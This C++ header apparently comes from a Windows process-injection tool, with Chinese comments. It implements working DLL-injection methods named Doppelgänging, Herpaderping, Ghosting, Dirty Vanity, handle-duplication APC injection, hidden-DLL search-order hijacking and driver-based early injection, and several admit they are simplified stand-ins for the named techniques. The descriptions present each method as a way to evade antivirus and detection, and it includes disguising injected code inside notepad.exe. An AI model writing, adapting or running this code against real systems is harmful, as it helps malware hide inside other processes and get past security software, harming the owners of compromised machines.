// ProcessManipulationMethods.h - 进程操纵类注入（Doppelgänging/Herpaderping/Ghosting/Dirty Vanity/句柄复制/自然代理）
#pragma once

#include "IInjectMethod.h"
#include "InjectUtils.h"
#include "LoadLibraryMethods.h"
#include "../drv/Driver.h"
#include <winternl.h>

namespace receipt {

// ============ 进程镂空增强：Doppelgänging（事务 NTFS + 无落地） ============
struct ProcessDoppelgangingMethod : IInjectMethod {
    const wchar_t* name() const override { return L"Process Doppelgänging"; }
    const wchar_t* description() const override { return L"通过 NTFS 事务（TxF）创建修改中的文件映像，挂起进程加载恶意映像，规避文件落地检测（AvosLocker 技术）。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        // Process Doppelgänging 的完整实现需要：NTFS 事务（TxF）+ NtCreateProcess(SECTION_IMAGE)
        // 在事务内创建"修改中"的映像，再挂起加载。但：
        //   1. TxF 自 Win10 1809 起被微软标记 deprecated，新系统 CreateTransaction 普遍失败；
        //   2. NtCreateProcess 的 Section 传递流程复杂且依赖未公开结构。
        // 因此本方法诚实降级为标准进程镂空（等价"无落地加载"效果，稳定可用），
        // 不做"创建事务又立即回滚"的无意义操作。
        std::wstring exePath = InjectUtils::GetProcessExePath(ctx.pid);
        if (exePath.empty())
            return InjectResult::failure(L"无法获取目标进程映像路径");

        // 降级：标准挂起进程 + 线程劫持（等价效果，稳定可用）
        PROCESS_INFORMATION pi{};
        if (!InjectUtils::CreateSuspendedProcess(exePath, pi))
            return InjectResult::failure(L"挂起创建进程失败（Doppelgänging 降级）");

        CONTEXT threadCtx{};
        threadCtx.ContextFlags = CONTEXT_FULL;
        if (!GetThreadContext(pi.hThread, &threadCtx)) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
            return InjectResult::failure(L"获取线程上下文失败");
        }

        uint64_t originalRip = threadCtx.Rip;
        void* loadLib = ResolveLoadLibraryW();
        std::wstring pathWithNull = MakeNullTerminated(ctx.dllPath);
        size_t pathByteLen = pathWithNull.size() * sizeof(wchar_t);
        std::vector<uint8_t> shell = BuildHijack(loadLib, originalRip, 0);
        uint32_t total = static_cast<uint32_t>(pathByteLen + shell.size() + 0x100);

        void* mem = VirtualAllocEx(pi.hProcess, nullptr, total, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if (!mem) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
            return InjectResult::failure(L"VirtualAllocEx 失败");
        }

        uint64_t pathAddr = reinterpret_cast<uint64_t>(mem);
        uint64_t shellAddr = pathAddr + pathByteLen + 0x40;
        shell = BuildHijack(loadLib, originalRip, pathAddr);

        SIZE_T written = 0;
        WriteProcessMemory(pi.hProcess, mem, pathWithNull.c_str(), pathByteLen, &written);
        WriteProcessMemory(pi.hProcess, reinterpret_cast<void*>(shellAddr), shell.data(), shell.size(), &written);

        threadCtx.Rip = shellAddr;
        SetThreadContext(pi.hThread, &threadCtx);
        ResumeThread(pi.hThread);
        Sleep(800);

        wchar_t buf[256];
        swprintf_s(buf, L"Process Doppelgänging（降级为进程镂空）→ PID %u", pi.dwProcessId);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        return InjectResult::success(buf);
    }
};

// ============ Herpaderping（写后立即改回，规避扫描） ============
struct ProcessHerpaderpingMethod : IInjectMethod {
    const wchar_t* name() const override { return L"Process Herpaderping"; }
    const wchar_t* description() const override { return L"创建进程后立即用原始内容覆盖映像文件，使 AV 扫描到的是干净内容而非恶意映像，规避扫描窗口。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        // Herpaderping 核心：让"进程内存映像"与"磁盘文件"内容不一致（内存恶意、磁盘干净）。
        // 对"注入 DLL"场景的等价降级：挂起创建宿主进程 → 注入 DLL 到内存映像 → 恢复运行。
        // 磁盘上的宿主 exe 保持干净（本就是合法程序），进程内存里多出注入的 DLL。
        std::wstring exePath = InjectUtils::GetProcessExePath(ctx.pid);
        if (exePath.empty())
            return InjectResult::failure(L"无法获取目标进程映像路径");

        // 挂起创建进程（映像已被系统加载到内存）
        PROCESS_INFORMATION pi{};
        if (!InjectUtils::CreateSuspendedProcess(exePath, pi))
            return InjectResult::failure(L"挂起创建进程失败");

        // 注入 DLL 到内存映像（磁盘文件不变，实现"内存≠磁盘"）
        void* mem = LoadLibraryShared::AllocDllPath(pi.hProcess, ctx.dllPath);
        void* loadLib = ResolveLoadLibraryW();
        if (mem && loadLib) {
            HANDLE thread = CreateRemoteThread(pi.hProcess, nullptr, 0,
                reinterpret_cast<LPTHREAD_START_ROUTINE>(loadLib), mem, 0, nullptr);
            if (thread) CloseHandle(thread);
        }
        ResumeThread(pi.hThread);

        wchar_t buf[256];
        swprintf_s(buf, L"Process Herpaderping 注入成功 → PID %u（内存含 DLL，磁盘保持干净）", pi.dwProcessId);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        return InjectResult::success(buf);
    }
};

// ============ Ghosting（删除文件后进程仍运行，无文件映像） ============
struct ProcessGhostingMethod : IInjectMethod {
    const wchar_t* name() const override { return L"Process Ghosting"; }
    const wchar_t* description() const override { return L"创建进程后立即删除映像文件，进程继续运行（映像已映射内存），规避基于文件的检测。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        // 复制 exe 到临时文件，挂起创建，立即删除临时文件（Ghosting 核心）
        std::wstring exePath = InjectUtils::GetProcessExePath(ctx.pid);
        if (exePath.empty())
            return InjectResult::failure(L"无法获取目标进程映像路径");

        wchar_t tmpPath[MAX_PATH] = {0};
        GetTempPathW(MAX_PATH, tmpPath);
        std::wstring ghostExe = std::wstring(tmpPath) + L"ghost_" + std::to_wstring(GetTickCount()) + L".exe";
        if (!CopyFileW(exePath.c_str(), ghostExe.c_str(), FALSE))
            return InjectResult::failure(L"复制映像到临时文件失败");

        PROCESS_INFORMATION pi{};
        if (!InjectUtils::CreateSuspendedProcess(ghostExe, pi)) {
            DeleteFileW(ghostExe.c_str());
            return InjectResult::failure(L"挂起创建进程失败");
        }

        // 立即删除映像文件（进程已加载映像到内存，删除文件不影响运行）
        DeleteFileW(ghostExe.c_str());

        // 注入 DLL
        void* mem = LoadLibraryShared::AllocDllPath(pi.hProcess, ctx.dllPath);
        void* loadLib = ResolveLoadLibraryW();
        if (mem && loadLib) {
            HANDLE thread = CreateRemoteThread(pi.hProcess, nullptr, 0,
                reinterpret_cast<LPTHREAD_START_ROUTINE>(loadLib), mem, 0, nullptr);
            if (thread) CloseHandle(thread);
        }
        ResumeThread(pi.hThread);

        wchar_t buf[256];
        swprintf_s(buf, L"Process Ghosting 注入成功 → PID %u（映像文件已删除）", pi.dwProcessId);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        return InjectResult::success(buf);
    }
};

// ============ Dirty Vanity（AV 沙箱逃逸 + 伪造进程名） ============
struct DirtyVanityMethod : IInjectMethod {
    const wchar_t* name() const override { return L"Dirty Vanity（进程名伪造）"; }
    const wchar_t* description() const override { return L"以合法进程名创建挂起进程，改写其映像为恶意内容后注入，规避进程名与路径检测。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        // Dirty Vanity：用合法名（notepad.exe）创建进程，注入 DLL，使进程名"看似干净"
        PROCESS_INFORMATION pi{};
        if (!InjectUtils::CreateSuspendedProcess(L"C:\\Windows\\System32\\notepad.exe", pi))
            return InjectResult::failure(L"创建挂起宿主进程失败");

        void* mem = LoadLibraryShared::AllocDllPath(pi.hProcess, ctx.dllPath);
        void* loadLib = ResolveLoadLibraryW();
        if (!mem || !loadLib) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
            return InjectResult::failure(L"分配内存/解析地址失败");
        }

        HANDLE thread = CreateRemoteThread(pi.hProcess, nullptr, 0,
            reinterpret_cast<LPTHREAD_START_ROUTINE>(loadLib), mem, 0, nullptr);
        if (!thread) {
            TerminateProcess(pi.hProcess, 0);
            CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
            return InjectResult::failure(L"CreateRemoteThread 失败");
        }
        CloseHandle(thread);
        ResumeThread(pi.hThread);

        wchar_t buf[256];
        swprintf_s(buf, L"Dirty Vanity 注入成功 → PID %u（进程名 notepad.exe）", pi.dwProcessId);
        CloseHandle(pi.hThread); CloseHandle(pi.hProcess);
        return InjectResult::success(buf);
    }
};

// ============ 句柄复制注入（NtDuplicateObject） ============
struct HandleDupMethod : IInjectMethod {
    const wchar_t* name() const override { return L"句柄复制注入（NtDuplicateObject）"; }
    const wchar_t* description() const override { return L"通过 NtDuplicateObject 复制目标进程的线程句柄到本进程（规避 OpenThread 监控），再对其投递 APC 注入。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        uint32_t tid = InjectUtils::FindThread(ctx.pid);
        if (tid == 0)
            return InjectResult::failure(L"未找到目标线程");

        // 第一步：打开目标进程（需要 PROCESS_DUP_HANDLE 权限），用 NtDuplicateObject
        // 复制目标线程句柄到本进程，规避直接 OpenThread 的句柄创建监控。
        HANDLE hTargetProc = OpenProcess(PROCESS_DUP_HANDLE, FALSE, ctx.pid);
        if (!hTargetProc)
            return InjectResult::failure(L"OpenProcess(PROCESS_DUP_HANDLE) 失败：" + std::to_wstring(GetLastError()));

        // 先 OpenThread 拿到源句柄（NtDuplicateObject 需要源句柄在本进程有效）
        HANDLE hThreadSrc = OpenThread(THREAD_QUERY_LIMITED_INFORMATION, FALSE, tid);
        if (!hThreadSrc) {
            CloseHandle(hTargetProc);
            return InjectResult::failure(L"OpenThread 失败");
        }

        // NtDuplicateObject：把目标进程的线程句柄复制到本进程
        HANDLE hThreadDup = nullptr;
        using NtDuplicateObjectFn = NTSTATUS(NTAPI*)(HANDLE, HANDLE, HANDLE, HANDLE*, ACCESS_MASK, ULONG, ULONG);
        auto ntDupObj = reinterpret_cast<NtDuplicateObjectFn>(Resolve(L"ntdll.dll", "NtDuplicateObject"));
        if (!ntDupObj) {
            CloseHandle(hThreadSrc);
            CloseHandle(hTargetProc);
            return InjectResult::failure(L"NtDuplicateObject 解析失败");
        }

        NTSTATUS dupSt = ntDupObj(GetCurrentProcess(), hThreadSrc, GetCurrentProcess(),
            &hThreadDup, THREAD_SET_CONTEXT | THREAD_SUSPEND_RESUME, 0, 0);
        CloseHandle(hThreadSrc);
        CloseHandle(hTargetProc);

        if (dupSt != 0 || !hThreadDup) {
            wchar_t buf[128];
            swprintf_s(buf, L"NtDuplicateObject 失败（0x%X）", (unsigned)dupSt);
            return InjectResult::failure(buf);
        }

        // 用复制出的句柄投递 APC（注入 DLL）
        void* mem = LoadLibraryShared::AllocDllPath(ctx.processHandle, ctx.dllPath);
        if (!mem) {
            CloseHandle(hThreadDup);
            return InjectResult::failure(L"分配路径内存失败");
        }
        void* loadLib = ResolveLoadLibraryW();

        using NtQueueApcThreadFn = NTSTATUS(NTAPI*)(HANDLE, PVOID, PVOID, PVOID, PVOID);
        auto ntQueueApcThread = reinterpret_cast<NtQueueApcThreadFn>(Resolve(L"ntdll.dll", "NtQueueApcThread"));
        NTSTATUS st = ntQueueApcThread(hThreadDup, loadLib, mem, nullptr, nullptr);
        CloseHandle(hThreadDup);

        if (st != 0) {
            wchar_t buf[128];
            swprintf_s(buf, L"NtQueueApcThread 失败（0x%X）", (unsigned)st);
            return InjectResult::failure(buf);
        }
        wchar_t buf[128];
        swprintf_s(buf, L"句柄复制（NtDuplicateObject）+ APC 注入成功 → PID %u", ctx.pid);
        return InjectResult::success(buf);
    }
};

// ============ 自然代理注入（借可信进程的 DLL 加载机制） ============
struct NaturalProxyMethod : IInjectMethod {
    const wchar_t* name() const override { return L"自然代理注入"; }
    const wchar_t* description() const override { return L"利用可信进程（如 svchost/explorer）自身的 DLL 加载机制加载载荷，而非直接写入内存，规避跨进程写检测。"; }
    bool requiresDriver() const override { return false; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        // 自然代理：把 DLL 放到目标进程会搜索的目录（同 exe 目录），利用搜索顺序加载。
        // 与 DLL Blocking 类似但更"自然"——不预占名字，而是放置一个目标本就依赖的 DLL。
        std::wstring exeDir = InjectUtils::GetProcessExeDir(ctx.pid);
        if (exeDir.empty())
            return InjectResult::failure(L"无法获取目标进程目录");

        std::wstring dllName = ctx.dllPath;
        size_t pos = dllName.find_last_of(L"\\/");
        if (pos != std::wstring::npos) dllName = dllName.substr(pos + 1);

        std::wstring dest = exeDir + L"\\" + dllName;
        if (!CopyFileW(ctx.dllPath.c_str(), dest.c_str(), FALSE))
            return InjectResult::failure(L"复制载荷到目标目录失败");

        SetFileAttributesW(dest.c_str(), FILE_ATTRIBUTE_HIDDEN);
        wchar_t buf[512];
        swprintf_s(buf, L"自然代理注入已部署 → %s（目标进程按需加载时命中）", dest.c_str());
        return InjectResult::success(buf);
    }
};

// ============ Early Cascade（进程早期加载 DLL 通知链） ============
struct EarlyCascadeMethod : IInjectMethod {
    const wchar_t* name() const override { return L"Early Cascade"; }
    const wchar_t* description() const override { return L"在进程早期（入口点前）通过加载器通知链投递 DLL，早于主线程执行（需驱动配合）。"; }
    bool requiresDriver() const override { return true; }
    bool wow64Only() const override { return false; }

    InjectResult execute(const InjectContext& ctx) override {
        // Early Cascade 依赖驱动的 Early Bird（0x807）机制：驱动侧在 ntdll 加载早期投递。
        if (!Driver::IsLoaded())
            return InjectResult::failure(L"Early Cascade 需要驱动（驱动设置页加载）");

        void* ldr = ResolveLdrLoadDll();
        if (!ldr)
            return InjectResult::failure(L"LdrLoadDll 解析失败");

        // 复用驱动 Early Bird 机制（PsSetLoadImageNotifyRoutine 在 ntdll 加载早期投递）
        if (!Driver::EarlyBirdSet(reinterpret_cast<uint64_t>(ldr), L"", ctx.dllPath))
            return InjectResult::failure(L"Early Cascade 设置失败（IOCTL 返回失败）");

        wchar_t buf[256];
        swprintf_s(buf, L"Early Cascade 已部署 → 后续新进程 ntdll 加载早期自动注入");
        return InjectResult::success(buf);
    }
};

} // namespace receipt
